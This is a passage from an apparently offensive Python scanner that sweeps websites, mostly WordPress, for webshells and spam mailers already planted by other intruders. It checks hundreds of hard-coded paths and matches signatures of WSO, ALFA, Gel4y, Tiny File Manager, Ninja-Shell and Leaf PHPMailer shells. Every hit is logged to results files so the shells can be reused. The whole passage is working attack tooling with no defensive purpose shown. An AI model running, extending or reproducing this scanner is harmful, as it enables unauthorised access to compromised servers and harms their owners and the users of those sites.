            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-includes/js/tinymce/skins/lightgray/img/index.php?p=\n')

        check = requests.get(url_http + '/.well-known/acme-challenge/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/.well-known/acme-challenge/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/wp-admin/network/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-admin/network/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/cgi-bin/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/cgi-bin/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/css/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/css/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/wp-admin/user/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-admin/user/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/img/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/img/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/wp-admin/css/colors/coffee/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-admin/css/colors/coffee/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/wp-admin/images/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-admin/images/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/images/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/images/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/wp-admin/js/widgets/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-admin/js/widgets/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/wp-admin/css/colors/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-admin/css/colors/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/wp-admin/includes/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-admin/includes/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/wp-admin/css/colors/blue/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-admin/css/colors/blue/xmrlpc.php?p=\n')

        check = requests.get(url_http + '/wp-admin/xmrlpc.php?p=', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Tiny File Manager' in check.text:
            succestiny(url_http)
            open('results/tiny.txt', 'a').write(url_http + '/wp-admin/xmrlpc.php?p=\n')
            
    except Exception as e:
        failed(url_http)
        
def checkabout(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-includes/Requests/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or '<b>Yanz Webshell!</b>' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/Requests/about.php\n')

        check = requests.get(url_http + '/wp-content/blogs.dir/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-content/blogs.dir/about.php\n')

        check = requests.get(url_http + '/wp-admin/images/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-admin/images/about.php\n')

        check = requests.get(url_http + '/wp-includes/blocks/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/blocks/about.php\n')

        check = requests.get(url_http + '/wp-includes/SimplePie/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/SimplePie/about.php\n')

        check = requests.get(url_http + '/wp-content/gallery/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-content/gallery/about.php\n')

        check = requests.get(url_http + '/wp-includes/images/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/images/about.php\n')

        check = requests.get(url_http + '/.well-known/pki-validation/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/.well-known/pki-validation/about.php\n')

        check = requests.get(url_http + '/wp-includes/rest-api/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/rest-api/about.php\n')

        check = requests.get(url_http + '/wp-includes/style-engine/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/style-engine/about.php\n')

        check = requests.get(url_http + '/wp-includes/ID3/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/ID3/about.php\n')

        check = requests.get(url_http + '/wp-admin/css/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-admin/css/about.php\n')

        check = requests.get(url_http + '/wp-content/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-content/about.php\n')

        check = requests.get(url_http + '/.well-known/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/.well-known/about.php\n')

        check = requests.get(url_http + '/cgi-bin/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/cgi-bin/about.php\n')

        check = requests.get(url_http + '/wp-includes/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/about.php\n')

        check = requests.get(url_http + '/wp-admin/includes/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-admin/includes/about.php\n')

        check = requests.get(url_http + '/images/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/images/about.php\n')

        check = requests.get(url_http + '/wp-includes/block-patterns/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/block-patterns/about.php\n')

        check = requests.get(url_http + '/wp-includes/pomo/about.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succestiny(url_http)
            open('results/about.txt', 'a').write(url_http + '/wp-includes/pomo/about.php\n')
            
    except Exception as e:
        failed(url_http)
        
def checkrandom(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-content/plugins/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-content/plugins/\n')

        check = requests.get(url_http + '/wp-content/plugins/wp-help/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-content/plugins/wp-help/\n')

        check = requests.get(url_http + '/wp-content/uploads/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-content/uploads/\n')

        check = requests.get(url_http + '/wp-content/uploads/2023/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-content/uploads/2023/\n')

        check = requests.get(url_http + '/wp-includes/Requests/Text/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-includes/Requests/Text/\n')

        check = requests.get(url_http + '/wp-includes/SimplePie/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-includes/SimplePie/\n')

        check = requests.get(url_http + '/wp-includes/rest-api/fields/cache/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-includes/rest-api/fields/cache/\n')

        check = requests.get(url_http + '/wp-content/uploads/2023/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-content/uploads/2023/\n')
 
        check = requests.get(url_http + '/wp-includes/Requests/Text/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-includes/Requests/Text/\n')

        check = requests.get(url_http + '/wp-includes/SimplePie/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-includes/SimplePie/\n')

        check = requests.get(url_http + '/wp-includes/rest-api/fields/cache/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-includes/rest-api/fields/cache/\n')

        check = requests.get(url_http + '/wp-includes/theme-compat/wp-aespa.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-includes/theme-compat/wp-aespa.php\n')
  
        check = requests.get(url_http + '/wp-content/themes/mTheme-Unus/css/css.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succescss(url_http)
            open('results/css.txt', 'a').write(url_http + '/wp-content/themes/mTheme-Unus/css/css.php\n')

        check = requests.get(url_http + '/wp-content/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php\n')

        check = requests.get(url_http + '/wp-content/themes/fiestaresidences/download.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/themes/fiestaresidences/download.php\n')
   
        check = requests.get(url_http + '/wp-content/themes/konzept/includes/uploadify/upload.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/themes/konzept/includes/uploadify/upload.php\n')
   
        check = requests.get(url_http + '/wp-content/plugins/wp-file-manager/lib/php/1975.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/wp-file-manager/lib/php/1975.php\n')
   
        check = requests.get(url_http + '/wp-content/plugins/dos2unix/dos2unix.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/dos2unix/dos2unix.php\n')

        check = requests.get(url_http + '/wp-content/plugins/wpyii2/wpyii2.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'value="Upload"' in check.text:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/wpyii2/wpyii2.php\n')
            
    except Exception as e:
        failed(url_http)

def checkrandom1(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)
     
        check = requests.get(url_http + '/simple.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '{Ninja-Shell}' in check.text or '<title>Simple File Manage Design by index.php</title>' in check.text or "title: 'Are you sure?'," in check.text or '<b>Yanz Webshell!</b>' in check.text or 'Mr.Combet' in check.text or '-rw-r--r--' in check.text:
            succesninja(url_http)
            open('results/Ninja-shells.txt', 'a').write(url_http + '/simple.php\n')

        check = requests.get(url_http + '/link.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '{Ninja-Shell}' in check.text or '<title>Simple File Manage Design by index.php</title>' in check.text or "title: 'Are you sure?'," in check.text or '<b>Yanz Webshell!</b>' in check.text or 'Mr.Combet' in check.text or '-rw-r--r--' in check.text:
            succesninja(url_http)
            open('results/Ninja-shells.txt', 'a').write(url_http + '/link.php\n')
            
        check = requests.get(url_http + '/shell20211028.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/shell20211028.php\n')            
           
        check = requests.get(url_http + '/.well-known/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/.well-known/\n')

        check = requests.get(url_http + '/index.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/index.php\n')
           
        check = requests.get(url_http + '/.well-known/acme-challenge/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/.well-known/acme-challenge/\n')

        check = requests.get(url_http + '/ALFA_DATA/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/ALFA_DATA/\n')

        check = requests.get(url_http + '/ALFA_DATA/alfacgiapi/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/ALFA_DATA/alfacgiapi/\n')

        check = requests.get(url_http + '/css/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/css/\n')           
         
        check = requests.get(url_http + '/wp-admin/css/colors/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-admin/css/colors/\n')

        check = requests.get(url_http + '/wp-admin/css/colors/blue/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-admin/css/colors/blue/\n')

        check = requests.get(url_http + '/wp-admin/network/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-admin/network/\n')

        check = requests.get(url_http + '/wp-content/ALFA_DATA/alfacgiapi/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-content/ALFA_DATA/alfacgiapi/\n')

        check = requests.get(url_http + '/wp-content/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-content/\n')

        check = requests.get(url_http + '/wp-content/patior/', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '//0x5a455553.github.io/MARIJUANA/icon.png' in check.text or 'drwxr-xr-x' in check.text:
            succesindex(url_http)
            open('results/index.txt', 'a').write(url_http + '/wp-content/patior/\n')
            
        check = requests.get(url_http + '/wp-admin/maint/moon.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<title>Gel4y' in check.text:
            succesmini(url_http)
            open('results/mini.txt', 'a').write(url_http + '/wp-admin/maint/moon.php\n')

        check = requests.get(url_http + '/.well-known/acme-challenge/moon.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<title>Gel4y' in check.text:
            succesmini(url_http)
            open('results/mini.txt', 'a').write(url_http + '/.well-known/acme-challenge/moon.php\n')

        check = requests.get(url_http + '/.well-known/pki-validation/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'x3x3x3x_5h3ll' in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/.well-known/pki-validation/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-admin/css/colors/blue/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'x3x3x3x_5h3ll' in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/wp-admin/css/colors/blue/atomlib.php\n')

        check = requests.get(url_http + '/wp-includes/Requests/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'x3x3x3x_5h3ll' in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/wp-includes/Requests/atomlib.php\n')

        check = requests.get(url_http + '/.well-known/acme-challenge/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'x3x3x3x_5h3ll' in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/.well-known/acme-challenge/atomlib.php\n')
          
    except Exception as e:
        failed(url_http)
        
        
def gaskan(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/wp-content/plugins/anttt/simple.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'input type="file" id="inputfile" name="inputfile"' in check.text:
            successimple(url_http)
            open('results/simple.txt', 'a').write(url_http + '/wp-content/plugins/anttt/simple.php\n')
        else:
            failed(url_http)

        check = requests.get(url_http + '/wp-content/plugins/TOPXOH/wDR.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'FilesMan' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/plugins/TOPXOH/wDR.php\n')

        check = requests.get(url_http + '/wp-content/plugins/wordpresss3cll/up.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'enctype="multipart/form-data"><input type="file" name="btul"><button>Gaskan<' in check.text:
            succesup(url_http)
            open('results/up.txt', 'a').write(url_http + '/wp-content/plugins/wordpresss3cll/up.php\n')

        check = requests.get(url_http + '/.well-known/admin.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text or 'File Manager </a>' in check.text or '{Ninja-Shell}' in check.text or 'File Upload :' in check.text or 'Gel4y' in check.text or 'Upload File :' in check.text:
            succesalfa(url_http)
            open('results/alfa.txt', 'a').write(site + '/.well-known/admin.php\n')

        check = requests.get(url_http + '/.well-known/acme-challenge/wp-signup.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'ALFA TEaM Shell - v4.1-Tesla' in check.text or 'Uname:' in check.text:
            succesalfa(url_http)
            open('results/alfa.txt', 'a').write(site + '/.well-known/acme-challenge/wp-signup.php\n')

        check = requests.get(url_http + '/wp-content/plugins/linkpreview/db.php?u', headers=headers, allow_redirects=True, verify=False, timeout=15)
        if 'input name="_upl" type="submit" id="_upl" value="Upload"' in check.text:
           succesbad(url_http)
           open('results/bad.txt', 'a').write(url_http + '/wp-content/plugins/linkpreview/db.php?u\n')

        check = requests.get(url_http + '/wp-content/themes/pridmag/db.php?u', headers=headers, allow_redirects=True, timeout=15)
        if 'input name="_upl" type="submit" id="_upl" value="Upload"' in check.content:
            succesbad(url_http)
            open('results/bad.txt', 'a').write(url_http + '/wp-content/themes/pridmag/db.php?u\n')

        check = requests.get(url_http + '/wp-admin/images/moon.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<title>Gel4y' in check.text:
            succesmini(url_http)
            open('results/mini.txt', 'a').write(url_http + '/wp-admin/images/moon.php\n')

        check = requests.get(url_http + '/wp-admin/js/widgets/moon.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '<title>Gel4y' in check.text:
            succesmini(url_http)
            open('results/mini.txt', 'a').write(url_http + '/wp-admin/js/widgets/moon.php\n')

        check = requests.get(url_http + '/min.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text or '<title>Gel4y' in check.text or '<!--%PDF-yt-->' in check.text or '<title>403WebShell</title>' in check.text or '<div class="corner text-secondary">shell bypass 403</div>' in check.text:
            succesthemes(url_http)
            open('results/themes.txt', 'a').write(url_http + '/min.php\n')
            
        check = requests.get(url_http + '/leafmailer2.8.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Leaf PHPMailer' in check.text:
            succesmailer(url_http)
            open('results/mailer.txt', 'a').write(url_http + '/leafmailer2.8.php\n')

        check = requests.get(url_http + '/leaf.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Leaf PHPMailer' in check.text:
            succesmailer(url_http)
            open('results/mailer.txt', 'a').write(url_http + '/leaf.php\n')
            
        check = requests.get(url_http + '/lf.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Leaf PHPMailer' in check.text:
            succesmailer(url_http)
            open('results/mailer.txt', 'a').write(url_http + '/lf.php\n')

        check = requests.get(url_http + '/leafmailer.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Leaf PHPMailer' in check.text:
            succesmailer(url_http)
